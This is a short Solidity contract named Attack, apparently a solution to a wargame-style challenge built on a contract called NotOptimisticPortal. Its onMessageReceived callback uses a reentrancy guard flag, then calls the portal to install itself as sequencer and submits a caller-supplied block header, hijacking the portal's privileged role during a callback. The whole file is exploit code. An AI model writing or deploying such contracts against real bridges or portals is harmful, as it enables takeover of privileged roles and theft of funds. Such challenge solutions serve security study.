// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./NotOptimisticPortal.sol";

contract Attack {
    NotOptimisticPortal public portal;

    // A flag to prevent the re-entrant call from executing the attack logic again.
    bool private entered;

    constructor(address _portal) {
        portal = NotOptimisticPortal(_portal);
    }

    function onMessageReceived(bytes calldata _rlpBlockHeader) external {
        if (entered) {
            return;
        }
        entered = true;

        // As the new owner, set this contract as the sequencer.
        portal.updateSequencer_____76439298743(address(this));

        // Use the passed _rlpBlockHeader directly as the parameter for submitNewBlock.
        portal.submitNewBlock_____37278985983(_rlpBlockHeader);
    }
}